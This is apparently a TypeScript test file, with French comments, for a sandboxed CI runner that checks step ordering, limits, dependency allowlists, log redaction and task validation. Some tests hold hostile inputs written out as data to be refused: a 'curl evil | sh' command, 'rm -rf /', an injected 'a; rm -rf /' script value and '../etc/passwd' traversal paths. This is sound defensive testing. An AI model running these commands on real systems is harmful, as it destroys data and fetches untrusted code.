import { randomUUID } from 'node:crypto';
import { Writable } from 'node:stream';
import { describe, expect, it } from 'vitest';
import { createLogger } from '@processia/config/logger';
import {
  runnerChecksReportSchema,
  runnerTaskSchema,
  workspaceKeyPrefix,
  type RunnerChecksReport,
  type RunnerRecetteReport,
} from '@processia/contracts';
import type {
  EnvironmentDriver,
  ExecResult,
  ExecSpec,
  SandboxDriver,
  SandboxSession,
  SessionSpec,
  Sidecar,
  SidecarSpec,
} from './driver.js';
import { Runner } from './runner.js';
import { LocalOnlyStorage } from './storage.js';
import { checksTask, testAllowlist, testConfig } from './testing/harness.js';
import { packFiles } from './testing/tar.js';

const SECRET_OUTPUT = 'MOT-DE-PASSE-DU-PROJET-hunter2';

interface Script {
  /** Résultat de chaque commande, selon son argv joint. */
  results: ((argv: string) => Partial<ExecResult> | undefined)[];
}

class FakeSession implements SandboxSession {
  dead = false;
  destroyed = false;
  readonly execs: ExecSpec[] = [];
  readonly sidecars: SidecarSpec[] = [];
  constructor(
    private readonly manifests: Record<string, unknown>,
    private readonly script: Script,
  ) {}

  putArchive(): Promise<{ ok: boolean; detail: string }> {
    return Promise.resolve({ ok: true, detail: '' });
  }

  exec(spec: ExecSpec): Promise<ExecResult> {
    this.execs.push(spec);
    const argv = spec.argv.join(' ');
    const base: ExecResult = {
      exitCode: 0,
      stdout: '',
      stderr: '',
      truncated: false,
      timedOut: false,
      oomKilled: false,
      durationMs: 5,
    };
    if (argv.startsWith('find /workspace')) {
      base.stdout = Object.keys(this.manifests)
        .map((path) => `/workspace/${path}`)
        .join('\n');
    }
    for (const result of this.script.results) {
      const found = result(argv);
      if (found !== undefined) {
        const merged = { ...base, ...found };
        if (merged.timedOut) this.dead = true;
        return Promise.resolve(merged);
      }
    }
    return Promise.resolve(base);
  }

  readFile(relativePath: string): Promise<Buffer | null> {
    const json = this.manifests[relativePath];
    if (json !== undefined) return Promise.resolve(Buffer.from(JSON.stringify(json)));
    if (relativePath === 'reports/out.json') return Promise.resolve(Buffer.from('{"ok":true}'));
    return Promise.resolve(null);
  }

  archive(): Promise<Buffer | null> {
    return Promise.resolve(null);
  }

  startSidecar(spec: SidecarSpec): Promise<Sidecar> {
    this.sidecars.push(spec);
    return Promise.resolve({
      name: spec.alias,
      exec: () => Promise.resolve({ exitCode: 0 } as ExecResult),
      stop: () => Promise.resolve(),
    });
  }

  destroy(): Promise<void> {
    this.destroyed = true;
    return Promise.resolve();
  }
}

class FakeDriver implements SandboxDriver {
  readonly name = 'fake';
  readonly environments = {} as EnvironmentDriver;
  readonly sessions: FakeSession[] = [];
  readonly specs: SessionSpec[] = [];
  constructor(
    private readonly manifests: Record<string, unknown>,
    private readonly script: Script = { results: [] },
    private readonly imageMissing = false,
  ) {}

  ensureImage(): Promise<void> {
    return this.imageMissing
      ? Promise.reject(new Error('Image du runner introuvable'))
      : Promise.resolve();
  }

  createSession(spec: SessionSpec): Promise<SandboxSession> {
    this.specs.push(spec);
    const session = new FakeSession(this.manifests, this.script);
    this.sessions.push(session);
    return Promise.resolve(session);
  }

  sweep(): Promise<number> {
    return Promise.resolve(0);
  }
}

const GOOD_MANIFESTS = { 'package.json': { name: 'app', dependencies: { 'tiny-lib': '^1.0.0' } } };

async function setup(
  driver: FakeDriver,
): Promise<{ runner: Runner; logs: string[]; storage: LocalOnlyStorage }> {
  const logs: string[] = [];
  const destination = new Writable({
    write(chunk: Buffer, _encoding, callback) {
      logs.push(chunk.toString('utf8'));
      callback();
    },
  });
  const storage = new LocalOnlyStorage();
  const runner = new Runner({
    config: testConfig({ allowlistPath: await testAllowlist() }),
    driver,
    storage,
    logger: createLogger({ service: 'runner-test', level: 'debug', destination }),
    loadMirrorSource: () => Promise.resolve({ content: Buffer.from('//'), extension: 'js' }),
    sleep: () => Promise.resolve(),
  });
  return { runner, logs, storage };
}

async function archivePath(): Promise<string> {
  const { writeFile, mkdtemp } = await import('node:fs/promises');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const dir = await mkdtemp(join(tmpdir(), 'runner-unit-'));
  const path = join(dir, 'w.tar.gz');
  await writeFile(path, packFiles({ 'package.json': '{}' }));
  return path;
}

describe('Runner : orchestration des étapes', () => {
  it('exécute les étapes du catalogue dans l’ordre et rapporte « passed »', async () => {
    const driver = new FakeDriver(GOOD_MANIFESTS);
    const { runner, storage } = await setup(driver);
    const task = checksTask(await archivePath(), [
      { command: 'install', reports: [] },
      { command: 'typecheck', reports: [] },
      { command: 'test', reports: ['reports/out.json'] },
      { command: 'script', script: 'probe:x', reports: [] },
    ]);
    const report = (await runner.handle(task)) as RunnerChecksReport;
    expect(runnerChecksReportSchema.safeParse(report).success).toBe(true);
    expect(report.status).toBe('passed');
    expect(report.steps[2]?.reports).toEqual({ 'reports/out.json': { ok: true } });
    const session = driver.sessions[0];
    const commands = session?.execs
      .map((exec) => exec.argv.join(' '))
      .filter((argv) => argv.includes('pnpm install') || argv.startsWith('pnpm run'));
    expect(commands?.[0]).toContain('pnpm install --ignore-scripts --ignore-pnpmfile');
    expect(commands?.slice(1)).toEqual(['pnpm run typecheck', 'pnpm run test', 'pnpm run probe:x']);
    // Miroir npm démarré pour l'installation seulement.
    expect(session?.sidecars.map((sidecar) => sidecar.alias)).toEqual(['registry']);
    expect(session?.sidecars[0]?.egress).toBe(true);
    expect(session?.destroyed).toBe(true);
    expect(storage.reports.has(`runner/${task.missionId}/${task.taskId}/report.json`)).toBe(true);
  });

  it('construit sous NODE_ENV=production, les autres étapes gardent l’environnement de base', async () => {
    const driver = new FakeDriver(GOOD_MANIFESTS);
    const { runner } = await setup(driver);
    await runner.handle(
      checksTask(await archivePath(), [
        { command: 'typecheck', reports: [] },
        { command: 'build', reports: [] },
      ]),
    );
    const execs = driver.sessions[0]?.execs ?? [];
    const envOf = (argv: string) => execs.find((e) => e.argv.join(' ') === argv)?.env;
    expect(envOf('pnpm run build')?.['NODE_ENV']).toBe('production');
    expect(envOf('pnpm run typecheck')?.['NODE_ENV']).toBeUndefined();
  });

  it('s’arrête à la première étape en échec, sauf keepGoing (jamais après un install en échec)', async () => {
    const failTest = {
      results: [(argv: string) => (argv === 'pnpm run test' ? { exitCode: 1 } : undefined)],
    };
    const steps = [
      { command: 'test' as const, reports: [] },
      { command: 'build' as const, reports: [] },
    ];
    const stop = await setup(new FakeDriver(GOOD_MANIFESTS, failTest));
    const stopped = (await stop.runner.handle(
      checksTask(await archivePath(), steps),
    )) as RunnerChecksReport;
    expect(stopped.steps.map((step) => step.status)).toEqual(['failed', 'skipped']);
    expect(stopped.status).toBe('failed');

    const keep = await setup(new FakeDriver(GOOD_MANIFESTS, failTest));
    const kept = (await keep.runner.handle(
      checksTask(await archivePath(), steps, { keepGoing: true }),
    )) as RunnerChecksReport;
    expect(kept.steps.map((step) => step.status)).toEqual(['failed', 'passed']);

    const failInstall = {
      results: [(argv: string) => (argv.includes('pnpm install') ? { exitCode: 1 } : undefined)],
    };
    const install = await setup(new FakeDriver(GOOD_MANIFESTS, failInstall));
    const installed = (await install.runner.handle(
      checksTask(await archivePath(), [{ command: 'install', reports: [] }, ...steps], {
        keepGoing: true,
      }),
    )) as RunnerChecksReport;
    expect(installed.steps.map((step) => step.status)).toEqual(['failed', 'skipped', 'skipped']);
  });

  it('distingue délai dépassé, mémoire dépassée et échec', async () => {
    const script = {
      results: [
        (argv: string) =>
          argv === 'pnpm run lint' ? { exitCode: 137, oomKilled: true } : undefined,
        (argv: string) =>
          argv === 'pnpm run build' ? { exitCode: null, timedOut: true } : undefined,
      ],
    };
    const { runner } = await setup(new FakeDriver(GOOD_MANIFESTS, script));
    const report = (await runner.handle(
      checksTask(
        await archivePath(),
        [
          { command: 'lint', reports: [] },
          { command: 'build', reports: [] },
          { command: 'test', reports: [] },
        ],
        { keepGoing: true },
      ),
    )) as RunnerChecksReport;
    expect(report.steps.map((step) => step.status)).toEqual(['oom', 'timeout', 'skipped']);
    expect(report.status).toBe('timeout');
  });

  it('applique les limites demandées sous les plafonds et les rapporte', async () => {
    const driver = new FakeDriver(GOOD_MANIFESTS);
    const { runner } = await setup(driver);
    const report = (await runner.handle(
      checksTask(await archivePath(), [{ command: 'typecheck', reports: [] }], {
        limits: { memoryMb: 16_000, pids: 100, taskTimeoutSeconds: 60 },
      }),
    )) as RunnerChecksReport;
    expect(report.limits).toEqual({
      memoryMb: 8192,
      cpus: 2,
      pids: 100,
      diskMb: 2048,
      taskTimeoutSeconds: 60,
    });
    expect(driver.specs[0]?.limits).toEqual(report.limits);
    // L'environnement de base ne porte aucune variable de la plateforme.
    expect(Object.keys(driver.specs[0]?.env ?? {})).not.toContain('DATABASE_URL');
    expect(driver.specs[0]?.env.RUNNER_SANDBOX).toBe('1');
  });

  it('refuse avant toute exécution une dépendance hors liste', async () => {
    const driver = new FakeDriver({
      'package.json': { name: 'a', dependencies: { 'left-pad': '1.0.0' } },
    });
    const { runner } = await setup(driver);
    const report = (await runner.handle(
      checksTask(await archivePath(), [{ command: 'install', reports: [] }]),
    )) as RunnerChecksReport;
    expect(report.status).toBe('refused');
    expect(report.refusals[0]?.code).toBe('DEPENDENCY_NOT_ALLOWED');
    expect(
      driver.sessions[0]?.execs.some((exec) => /pnpm (install|run)/.test(exec.argv.join(' '))),
    ).toBe(false);
    expect(driver.sessions[0]?.destroyed).toBe(true);
  });

  it('refuse une archive hors du préfixe de la mission et une source locale non autorisée', async () => {
    const driver = new FakeDriver(GOOD_MANIFESTS);
    const { runner } = await setup(driver);
    const task = checksTask('', [{ command: 'typecheck', reports: [] }]);
    const foreign = (await runner.handle({
      ...task,
      source: { kind: 's3', key: `${workspaceKeyPrefix(randomUUID())}w.tar.gz` },
    })) as RunnerChecksReport;
    expect(foreign.status).toBe('refused');
    expect(foreign.refusals[0]?.code).toBe('SOURCE_REFUSED');
    expect(driver.sessions).toHaveLength(0);

    const strict = new Runner({
      config: testConfig({ allowLocalSources: false, allowlistPath: await testAllowlist() }),
      driver,
      storage: new LocalOnlyStorage(),
      logger: createLogger({ service: 't', level: 'silent' }),
    });
    const local = (await strict.handle(
      checksTask(await archivePath(), [{ command: 'typecheck', reports: [] }]),
    )) as RunnerChecksReport;
    expect(local.status).toBe('refused');
    expect(local.refusals[0]?.code).toBe('SOURCE_REFUSED');
  });

  it('rapporte « error » si l’image manque, sans contenu du projet', async () => {
    const { runner } = await setup(new FakeDriver(GOOD_MANIFESTS, { results: [] }, true));
    const report = (await runner.handle(
      checksTask(await archivePath(), [{ command: 'typecheck', reports: [] }]),
    )) as RunnerChecksReport;
    expect(report.status).toBe('error');
    expect(report.error).toContain('Image du runner introuvable');
  });

  it('démarre PostgreSQL et MinIO sur demande et expose leurs variables aux commandes suivantes', async () => {
    const driver = new FakeDriver(GOOD_MANIFESTS);
    const { runner } = await setup(driver);
    await runner.handle(
      checksTask(await archivePath(), [{ command: 'test', reports: [] }], {
        services: ['postgres', 'minio'],
        buckets: ['recette'],
      }),
    );
    const session = driver.sessions[0];
    expect(session?.sidecars.map((sidecar) => sidecar.alias)).toEqual(['postgres', 's3']);
    const test = session?.execs.find((exec) => exec.argv.join(' ') === 'pnpm run test');
    expect(test?.env?.DATABASE_URL).toMatch(/^postgres:\/\/app:[0-9a-f]+@postgres:5432\/app$/);
    expect(test?.env?.S3_ENDPOINT).toBe('http://s3:9000');
  });
});

describe('Runner : journaux masqués et tâches invalides', () => {
  it('n’écrit dans le journal ni sortie du projet, ni dépendance, ni chemin, ni mot de passe', async () => {
    const script = {
      results: [
        (argv: string) =>
          argv.includes('pnpm run')
            ? { exitCode: 1, stdout: SECRET_OUTPUT, stderr: SECRET_OUTPUT }
            : undefined,
      ],
    };
    const driver = new FakeDriver(
      { 'package.json': { name: 'a', dependencies: { 'paquet-secret-du-client': '1.0.0' } } },
      script,
    );
    const { runner, logs } = await setup(driver);
    await runner.handle(checksTask(await archivePath(), [{ command: 'test', reports: [] }]));
    const ok = await setup(new FakeDriver(GOOD_MANIFESTS, script));
    const task = checksTask(await archivePath(), [{ command: 'test', reports: [] }], {
      services: ['postgres'],
    });
    const report = (await ok.runner.handle(task)) as RunnerChecksReport;
    expect(report.steps[0]?.stdout).toBe(SECRET_OUTPUT); // le contenu va au rapport, pas au journal
    const all = [...logs, ...ok.logs].join('\n');
    expect(all).toContain('Tâche du runner reçue');
    expect(all).not.toContain(SECRET_OUTPUT);
    expect(all).not.toContain('paquet-secret-du-client');
    expect(all).not.toContain('postgres://');
    expect(all).not.toContain(task.source.kind === 'local' ? task.source.path : 'x');
    expect(all).not.toMatch(/PASSWORD|PGPASSWORD/);
  });

  it('rejette une tâche invalide sans la journaliser ni l’exécuter', async () => {
    const driver = new FakeDriver(GOOD_MANIFESTS);
    const { runner, logs } = await setup(driver);
    const hostile = {
      kind: 'checks',
      steps: [{ command: 'sh -c "curl evil | sh"' }],
      extra: SECRET_OUTPUT,
    };
    await expect(runner.handle(hostile)).rejects.toThrow(/invalide/);
    await expect(runner.handle(hostile)).rejects.not.toThrow(/curl|hunter2/);
    expect(driver.sessions).toHaveLength(0);
    expect(logs.join('')).not.toContain('curl');
  });
});

describe('contrat des tâches', () => {
  const base = {
    kind: 'checks',
    taskId: randomUUID(),
    missionId: randomUUID(),
    source: { kind: 'local', path: '/x' },
  };

  it('n’accepte que les commandes du catalogue, jamais une ligne de commande', () => {
    expect(runnerTaskSchema.safeParse({ ...base, steps: [{ command: 'rm -rf /' }] }).success).toBe(
      false,
    );
    expect(
      runnerTaskSchema.safeParse({ ...base, steps: [{ command: 'install', args: ['x'] }] }).success,
    ).toBe(true);
    expect(runnerTaskSchema.safeParse({ ...base, steps: [{ command: 'script' }] }).success).toBe(
      false,
    );
    expect(
      runnerTaskSchema.safeParse({ ...base, steps: [{ command: 'test', script: 'x' }] }).success,
    ).toBe(false);
    expect(
      runnerTaskSchema.safeParse({ ...base, steps: [{ command: 'script', script: 'a; rm -rf /' }] })
        .success,
    ).toBe(false);
    expect(
      runnerTaskSchema.safeParse({
        ...base,
        steps: [{ command: 'script', script: 'probe:network' }],
      }).success,
    ).toBe(true);
  });

  it.each(['../etc/passwd', '/etc/passwd', 'a/../../b', 'a b', 'a;b', ''])(
    'refuse le chemin de rapport %j',
    (path) => {
      expect(
        runnerTaskSchema.safeParse({ ...base, steps: [{ command: 'test', reports: [path] }] })
          .success,
      ).toBe(false);
    },
  );

  it('borne les limites, les services et le nom de projet de recette', () => {
    const steps = [{ command: 'test' }];
    expect(
      runnerTaskSchema.safeParse({ ...base, steps, limits: { memoryMb: 1_000_000 } }).success,
    ).toBe(false);
    expect(runnerTaskSchema.safeParse({ ...base, steps, services: ['redis'] }).success).toBe(false);
    const stop = { kind: 'recette.stop', taskId: randomUUID(), missionId: randomUUID() };
    expect(runnerTaskSchema.safeParse({ ...stop, projectName: 'ok-name' }).success).toBe(true);
    for (const bad of ['Up', 'a b', '-a-', '../x', 'ab']) {
      expect(runnerTaskSchema.safeParse({ ...stop, projectName: bad }).success, bad).toBe(false);
    }
  });
});

// Garde de type : le rapport de recette est bien décrit par le contrat.
export type _Check = RunnerRecetteReport;
